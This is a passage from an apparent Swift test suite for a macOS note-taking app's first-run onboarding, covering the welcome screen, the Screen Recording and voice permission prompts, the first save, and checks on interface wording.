        ok("Esc on the welcome saves nothing and keeps the name", r.model.items.isEmpty && r.model.activeName == "My project")
        ok("it is not shown again", FirstRun.stepAtLaunch(r.model) == nil)
    }
    do {
        let r = Rig(); defer { r.cleanup() }
        let f = FirstRunFlow(model: r.model, step: .welcome)
        f.windowClosed()
        ok("the close button on the welcome ends first run", f.finished && r.defaults.bool(forKey: FirstRun.doneKey) && r.model.activeName == "My project")
    }
    do {
        // The shortcut is live from the first second. A save while the video is up is not the lesson, and it must not end first run.
        let r = Rig(); defer { r.cleanup() }
        let f = FirstRunFlow(model: r.model, step: .welcome)
        r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        ok("a save on the welcome does not end first run", !f.finished && f.step == .welcome && r.model.items.count == 1)
        ok("a save on the welcome opens no Timeline", r.model.view != .panel, "\(r.model.view)")
        f.begin()
        ok("Get started after a save ends it with no payoff", f.finished && r.model.view != .panel)
    }
    do {
        // The video is a file inside the app. With no bundle there is no file, and the welcome must still build.
        let empty = Bundle(path: NSTemporaryDirectory()) ?? Bundle()
        ok("no bundle: no video file", WelcomeMedia.videoURL(in: empty) == nil)
        ok("no bundle: no poster file", WelcomeMedia.posterURL(in: empty) == nil)
        ok("the stage keeps the video's 16:10 shape", abs(WelcomeMedia.aspect - 1.6) < 0.001)
        let r = Rig(); defer { r.cleanup() }
        let host = NSHostingView(rootView: FirstRunView(model: r.model, flow: FirstRunFlow(model: r.model, step: .welcome), openSettings: {}))
        host.frame = NSRect(origin: .zero, size: FirstRun.size(for: .welcome)); host.layoutSubtreeIfNeeded()
        ok("the welcome view lays out at its window size", host.fittingSize.width > 0 && host.fittingSize.height > 0, "\(host.fittingSize)")
        let r2 = Rig(); defer { r2.cleanup() }
        r2.cap.hasPermission = false
        let host2 = NSHostingView(rootView: FirstRunView(model: r2.model, flow: FirstRunFlow(model: r2.model, step: .allow), openSettings: {}))
        host2.frame = NSRect(origin: .zero, size: FirstRun.size(for: .allow)); host2.layoutSubtreeIfNeeded()
        ok("the permissions view lays out at its window size", host2.fittingSize.width > 0 && host2.fittingSize.height <= FirstRun.size(for: .allow).height, "\(host2.fittingSize)")
    }
    // the welcome's words
    do {
        let fixed = Words.welcomeFixed
        let count = fixed.reduce(0) { $0 + Words.count($1) }
        ok("welcome words: counted as a state of the budget list", Words.budgets.contains { $0.state.hasPrefix("first-run window, welcome") && $0.strings == fixed })
        ok("welcome words: inside 70", count <= 70, "\(count)")
        ok("welcome words: every string passes the banned-word list", fixed.allSatisfy { Words.everyString.contains($0) })
        ok("welcome words: the video label is held to the banned list too", Words.everyString.contains(Words.welcomeVideoLabel))
        ok("welcome words: no em dash, middot, exclamation mark or symbol", (fixed + [Words.welcomeVideoLabel]).allSatisfy { s in !["—", "·", "!", "✓", "●"].contains { s.contains($0) } })
        ok("welcome words: three use cases", Words.welcomeUses.count == 3)
        ok("welcome words: they are labelled as examples", Words.welcomeExamples == "Example uses" && fixed.contains(Words.welcomeExamples))
        ok("welcome words: no use names a tool or a job title", !Words.welcomeUses.contains { u in ["claude", "cursor", "designer", "case stud"].contains { (u.head + u.line).lowercased().contains($0) } })
        ok("welcome words: names no cloud service the app does not use", !Words.welcomePrivate.lowercased().contains("icloud"))
    }

    // ---- the permissions step ----
    do {
        // Everything is already on: nothing to ask, so the step is skipped.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.voice.isGranted = true
        f.begin()
        ok("permissions: everything already on skips the step", f.step == .tryIt, "\(f.step)")
        ok("permissions: and watches nothing", r.sched.pending[FirstRunFlow.watchKey] == nil)
    }
    do {
        // A build with no usage strings has no voice row, and must not wait for one.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.voice.isAvailable = false
        f.begin()
        ok("permissions: no voice row without usage strings, and Screen Recording on skips the step", !f.voiceAvailable && f.step == .tryIt, "\(f.step)")
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        QuietWindows.resetOpened()
        r.cap.hasPermission = false
        f.begin()
        ok("permissions: Screen Recording off shows the step", f.step == .allow, "\(f.step)")
        ok("permissions: it is remembered", r.defaults.string(forKey: FirstRun.stepKey) == "allow")
        ok("permissions: the grants are watched", r.sched.pending[FirstRunFlow.watchKey] != nil)
        ok("permissions: nothing is asked until a button is pressed", r.cap.requested == 0 && r.voice.requests == 0, "\(r.cap.requested) \(r.voice.requests)")
        ok("permissions: the real model resumes there", FirstRun.stepAtLaunch(r.model) == .allow)
        ok("permissions: the Screen Recording button asks", !f.screenOpensSettings && !f.screenGranted)
        // the first press asks macOS
        f.allow()
        ok("permissions: the first press asks macOS once", r.cap.requested == 1 && f.asked && r.model.screenAsked, "\(r.cap.requested)")
        ok("permissions: it does not open System Settings the first time", !QuietWindows.wouldHaveOpened.contains { $0 == SettingsLogic.screenRecordingPane })
        ok("permissions: the button now says Reset and allow", f.screenOpensSettings)
        // macOS does not prompt twice, and an entry left by an update would stay off, so a later press clears this app's own entry and asks again
        f.allow()
        ok("permissions: a later press resets this app's entry and asks again (owner, 2026-12-12)", r.cap.resets == 2 && r.cap.requested == 2, "\(r.cap.resets) \(r.cap.requested)")
        ok("permissions: a later press does not open System Settings", !QuietWindows.wouldHaveOpened.contains { $0 == SettingsLogic.screenRecordingPane })
        // still off: the timer keeps watching and the step stays
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: still off keeps the step and keeps watching", f.step == .allow && !f.finished && r.sched.pending[FirstRunFlow.watchKey] != nil)
        // granted: the row follows, the step waits for Continue
        r.cap.hasPermission = true
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a grant redraws the row and does not move the step", f.step == .allow && f.screenGranted && !f.finished, "\(f.step)")
        ok("permissions: it keeps watching, because the voice row may still change", r.sched.pending[FirstRunFlow.watchKey] != nil)
        f.next()
        ok("permissions: Continue goes to the try step and stops the watch", f.step == .tryIt && r.sched.pending[FirstRunFlow.watchKey] == nil)
        await save(r, note: "after the grant")
        ok("permissions: the save after the grant ends first run with the Timeline", f.finished && r.model.view == .panel, "\(r.model.view)")
    }
    do {
        // Continue never waits for a grant: a person can say no to both.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false
        f.begin(); f.next()
        ok("permissions: Continue works with nothing allowed", f.step == .tryIt && !f.finished)
        ok("permissions: and asked nothing", r.cap.requested == 0 && r.voice.requests == 0)
    }
    do {
        // the voice row: Speech Recognition and Microphone together
        let (r, f, _) = fresh(); defer { r.cleanup() }
        f.begin()
        ok("voice: the step shows with voice off", f.step == .allow && f.voiceAvailable && !f.voiceGranted)
        await f.allowVoice()
        ok("voice: the first press asks macOS once", r.voice.requests == 1 && f.askedVoice && f.voiceGranted, "\(r.voice.requests)")
        await f.allowVoice()
        ok("voice: once granted, a press asks nothing", r.voice.requests == 1)
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.voice.refuse = true
        QuietWindows.resetOpened()
        f.begin(); await f.allowVoice()
        ok("voice: a refusal is shown", f.voiceRefused && !f.voiceGranted && r.voice.requests == 1)
        ok("voice: a refusal opens nothing by itself", QuietWindows.wouldHaveOpened.isEmpty)
        await f.allowVoice()
        ok("voice: the next press opens the pane and never asks again", r.voice.requests == 1 && QuietWindows.wouldHaveOpened.contains { $0 == SettingsLogic.privacyPane("Privacy_Microphone") })
        f.next()
        ok("voice: a refusal does not stop Continue", f.step == .tryIt)
    }
    do {
        // Screen Recording is asked once per version, not on every failed save.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false
        toTry(f)
        r.model.hotkeyPressed(); await r.settle()
        ok("once: the first save with no grant asks macOS", r.cap.requested == 1 && r.model.view == .error(.screenOff), "\(r.cap.requested)")
        r.model.dismissError()
        r.model.hotkeyPressed(); await r.settle()
        ok("once: the second save with no grant does not ask again", r.cap.requested == 1 && r.model.view == .error(.screenOff), "\(r.cap.requested)")
        ok("once: the error offers Reset and allow, which acts at every press", IslandError.screenOff.fix == Words.resetScreen)
        r.defaults.set("0.0.1", forKey: "screenAskedVersion")
        ok("once: a new version of the app may ask once more", !r.model.screenAsked)
        r.model.dismissError(); r.model.hotkeyPressed(); await r.settle()
        ok("once: and does, one time", r.cap.requested == 2 && r.model.screenAsked, "\(r.cap.requested)")
    }
    do {
        // The press in first run counts as the one ask, so a failed save right after it does not ask a second time.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false
        f.begin(); f.allow()
        toTry(f)
        r.model.hotkeyPressed(); await r.settle()
        ok("once: the first run press and a failed save ask once between them", r.cap.requested == 1, "\(r.cap.requested)")
    }
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        f.skip()
        ok("permissions: Skip and Esc never ask macOS", r.cap.requested == 0 && r.voice.requests == 0, "\(r.cap.requested)")
        ok("permissions: Skip ends it and saves nothing", f.finished && closes() == 1 && r.model.items.isEmpty)
        ok("permissions: Skip stops the watch", r.sched.pending[FirstRunFlow.watchKey] == nil)
        ok("permissions: Skip opens no panel", r.model.view == .collapsed, "\(r.model.view)")
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin(); f.windowClosed()
        ok("permissions: the close button ends it for good", f.finished && r.defaults.bool(forKey: FirstRun.doneKey))
        ok("permissions: the close button stops the watch", r.sched.pending[FirstRunFlow.watchKey] == nil)
        ok("permissions: the close button never asks macOS", r.cap.requested == 0 && r.voice.requests == 0)
    }
    do {
        // The grant lands and the person presses the shortcut before the timer has looked.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        r.cap.hasPermission = true
        await save(r, note: "fast")
        ok("permissions: a save that beat the timer still ends it", f.finished && r.model.items.count == 1)
        ok("permissions: and still opens the Timeline", r.model.view == .panel, "\(r.model.view)")
    }
    do {
        // A card is open when the timer ticks: the step waits for the card, and the card closing ends first run with the Timeline.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        r.cap.hasPermission = true; r.model.hotkeyPressed(); await r.settle()
        ok("permissions: setup, the card is open and the step is still the permissions step", r.model.view == .card && f.step == .allow, "\(r.model.view) \(f.step)")
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a tick with a card open leaves it be", f.step == .allow && !f.finished && r.model.view == .card, "\(f.step) \(f.finished) \(r.model.view)")
        r.model.draft = "kept"; r.model.closeCard(.save)
        ok("permissions: the card closing ends it with the Timeline", f.finished && r.model.view == .panel, "\(r.model.view)")
        ok("permissions: the note is kept", r.model.items.first?.note == "kept")
    }
    do {
        // Something was saved with no card open (from the panel's field or the Library) while the step was up: nothing left to teach.
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        r.cap.hasPermission = false; f.begin()
        _ = r.model.addNote("from the library", to: r.model.activeProject)
        r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a save made elsewhere ends it quietly", f.finished && closes() == 1 && r.model.view != .panel, "\(f.finished) \(r.model.view)")
    }
    do {
        // Opening on the step (a relaunch) arms the watch.
        let r = Rig(); defer { r.cleanup() }
        r.cap.hasPermission = false
        let f = FirstRunFlow(model: r.model, step: .allow)
        ok("permissions: opening on the step watches the grants", r.sched.pending[FirstRunFlow.watchKey] != nil)
        r.cap.hasPermission = true; r.sched.fire(FirstRunFlow.watchKey)
        ok("permissions: a grant updates the row", f.screenGranted && f.step == .allow)
    }

    // ---- the try step, with the Timeline as the payoff ----
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f); await save(r, note: "Single page beats three steps")
        ok("the first closed card ends first run", f.finished && r.defaults.bool(forKey: FirstRun.doneKey))
        ok("the window closes once", closes() == 1, "\(closes())")
        ok("the remembered step is cleared", r.defaults.string(forKey: FirstRun.stepKey) == nil)
        ok("the Timeline opens", r.model.view == .panel && r.model.tab == .timeline, "\(r.model.view)")
        ok("the note is in the log", r.model.items.first?.note == "Single page beats three steps")
        ok("the panel does not take the keyboard", !KeyRule.allowsKey(view: r.model.view, cardHasKeyboard: false, userClicked: false))
        ok("nothing was invented: one item", r.model.items.count == 1, "\(r.model.items.count)")
        ok("Annote did not read the clipboard", r.clip.reads == 0, "\(r.clip.reads)")
    }
    // Esc on the card still counts: the item is saved with no note
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); await save(r, note: "typed then dropped", skip: true)
        ok("Esc ends it too", f.finished)
        ok("Esc keeps the item and drops the note", r.model.items.count == 1 && r.model.items.first?.note.isEmpty == true)
    }
    // ⌘Return and the idle timer end it as well
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.model.hotkeyPressed(); await r.settle(); r.model.draft = "x"; r.model.closeCard(.save, copy: true)
        ok("Return and Copy ends it", f.finished && r.model.items.count == 1)
    }
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        // The idle timer no longer closes the card (owner, 2026-12-12): it hands the keyboard back and the card stays, so first run keeps waiting.
        toTry(f); r.model.hotkeyPressed(); await r.settle(); r.model.cardClicked(); r.model.draftChanged(); r.sched.fire("idle")
        ok("the idle timeout does not end it: the card stays and only the keyboard goes back", !f.finished && r.model.view == .card && !r.model.cardHasKeyboard && r.model.items.count == 1, "\(r.model.view) \(f.finished)")
        r.model.closeCard(.skip)
        ok("closing that card ends it", f.finished)
    }
    // Undo does not end the try step
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.model.hotkeyPressed(); await r.settle(); r.model.deleteCardItem()
        ok("Delete keeps the try step waiting", f.step == .tryIt && !f.finished)
        ok("Delete removed the item", r.model.items.isEmpty)
        await save(r, note: "again")
        ok("the next save ends it", f.finished)
    }
    // nothing saved: stays on the try step
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f); r.cap.hasPermission = false
        r.model.hotkeyPressed(); await r.settle()
        ok("no Screen Recording: the grant is asked for", r.cap.requested == 1, "\(r.cap.requested)")
        ok("no Screen Recording: the error shows", r.model.view == .error(.screenOff), "\(r.model.view)")
        ok("no Screen Recording: the try step keeps waiting", f.step == .tryIt && !f.finished && closes() == 0)
        r.cap.hasPermission = true; r.cap.outcome = .cancelled
        r.model.hotkeyPressed(); await r.settle()
        ok("a cancelled selection keeps waiting", !f.finished && r.model.items.isEmpty)
        r.cap.outcome = .failed
        r.model.hotkeyPressed(); await r.settle()
        ok("a failed capture keeps waiting", !f.finished && r.model.items.isEmpty)
        r.cap.outcome = .noPermission
        r.model.hotkeyPressed(); await r.settle()
        ok("a grant that has not taken effect keeps waiting", !f.finished && r.model.items.isEmpty)
    }
    // Skip, Esc and the close button on the try step
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f); f.skip()
        ok("Skip ends it for good", f.finished && r.defaults.bool(forKey: FirstRun.doneKey) && closes() == 1)
        ok("Skip saves nothing", r.model.items.isEmpty)
        ok("Skip opens no panel", r.model.view == .collapsed, "\(r.model.view)")
        ok("Skip clears the step", r.defaults.string(forKey: FirstRun.stepKey) == nil)
        f.skip(); f.windowClosed()
        ok("it only ends once", closes() == 1, "\(closes())")
    }
    do {
        // A save after Skip must not reopen anything.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); f.skip(); await save(r, note: "later")
        ok("a save after Skip opens no panel", r.model.view != .panel, "\(r.model.view)")
    }
    // the shortcut cannot be registered: a notice window, and the try step says so too
    do {
        let r = Rig(); defer { r.cleanup() }
        r.keys.refuse = .taken
        let m = AppModel(vault: Vault(root: r.root), clipboard: r.clip, front: r.front, capture: r.cap, hotkeys: r.keys, systemShortcuts: r.sys, corners: r.corners, scheduler: r.sched, defaults: r.defaults)
        m.voiceAccess = r.voice
        m.start()
        ok("setup: the shortcut did not register", m.hotkeyProblem == .taken, "\(String(describing: m.hotkeyProblem))")
        ok("a dead shortcut raises the notice and puts nothing in the island", m.hotkeyNotice == .taken && m.view == .collapsed, "\(String(describing: m.hotkeyNotice)) \(m.view)")
        let f = FirstRunFlow(model: m); toTry(f)
        ok("a dead shortcut leaves the try step up, for the view to say so", f.step == .tryIt && !f.finished && m.hotkeyProblem != nil)
        ok("the view's line for it passes the banned-word list", Words.everyString.contains(Words.hotkeyLost))
        f.skip()
        ok("Skip still works then", f.finished && r.defaults.bool(forKey: FirstRun.doneKey))
    }
    // Notch gestures off: no panel, the card's own Saved is the payoff
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.model.setNotchGestures(false)
        toTry(f); await save(r, note: "x")
        ok("gestures off: it still ends", f.finished)
        ok("gestures off: no panel opens", r.model.view != .panel, "\(r.model.view)")
    }
    // the island is busy with something else
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.model.hotkeyPressed(); await r.settle()
        r.model.closeCard(.save, copy: true)       // the island now shows the confirmation
        ok("a busy island is left alone", f.finished && r.model.view != .panel, "\(r.model.view)")
    }
    // the hook is released, so a later card does not reach a finished flow
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); f.skip()
        ok("the hook is released", r.model.onCardClosed == nil)
    }
    // the folder is missing (an unplugged drive chosen in Settings)
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f)
        r.model.vault.relocate(to: URL(fileURLWithPath: "/Volumes/annote-no-such-drive-\(UUID().uuidString)/Annote"))
        r.model.hotkeyPressed(); await r.settle()
        ok("a missing folder says so", r.model.view == .error(.folderMissing), "\(r.model.view)")
        ok("a missing folder saves nothing and keeps waiting", r.model.items.isEmpty && r.cap.selects.isEmpty && !f.finished && closes() == 0)
    }
    // the grant is taken away again after the permissions step (the ad hoc signature changes on a rebuild): the press says so
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.cap.hasPermission = false
        r.model.hotkeyPressed(); await r.settle()
        ok("a lost grant at the try step still waits", f.step == .tryIt && !f.finished && r.model.view == .error(.screenOff), "\(r.model.view)")
    }

    // the words
    do {
        let strings = [Words.firstRunContinue, Words.firstRunTry, Words.firstRunSkip, Words.firstRunLine, Words.firstRunAllowTitle, Words.firstRunAllow, Words.permScreenWhy, Words.permVoice, Words.permVoiceWhy]
        ok("the labels pass the banned-word list", strings.allSatisfy { Words.everyString.contains($0) })
        ok("each step is a counted state", ["first-run window, allow access (assumed 24)", "first-run window, try it", "first-run window, try it, shortcut taken", "shortcut notice window (assumed 32)"]
            .allSatisfy { n in Words.budgets.contains { $0.state == n } })
        ok("the try step says nothing about permissions", !Words.firstRunTry.lowercased().contains("permission") && !Words.firstRunLine.lowercased().contains("permissi"))
        ok("each permission has one short reason", [Words.permScreenWhy, Words.permVoiceWhy].allSatisfy { Words.count($0) <= 8 })
        ok("the voice reason says it stays on this Mac", Words.permVoiceWhy.contains("Stays on this Mac"))
        ok("the note placeholder is Add a note", Words.placeholder == "Add a note")
    }
    // the shortcut notice window's words
    do {
        let causes = [HotkeyProblem.macOS("the next input source"), .macOS("Spotlight"), .taken, .failed(1), .needsModifier].map(Words.noticeCause)
        ok("notice words: every string passes the banned-word list", ([Words.noticeTitle, Words.noticeFix, Words.openKeyboardShortcuts] + causes).allSatisfy { Words.everyString.contains($0) })
        ok("notice words: the macOS cause names what macOS uses it for", Words.noticeCause(.macOS("the next input source")).contains("the next input source"))
        let worst = [Words.noticeTitle, Words.noticeCause(.macOS("the next input source")), Words.noticeFix, Words.openKeyboardShortcuts, "Space", Words.openSettings, Words.close].reduce(0) { $0 + Words.count($1) }
        ok("notice words: inside 32", worst <= 32, "\(worst)")
        ok("notice words: no em dash, middot, exclamation mark or symbol", ([Words.noticeTitle, Words.noticeFix, Words.openKeyboardShortcuts] + causes).allSatisfy { s in !["—", "·", "!", "✓", "●"].contains { s.contains($0) } })
    }
}
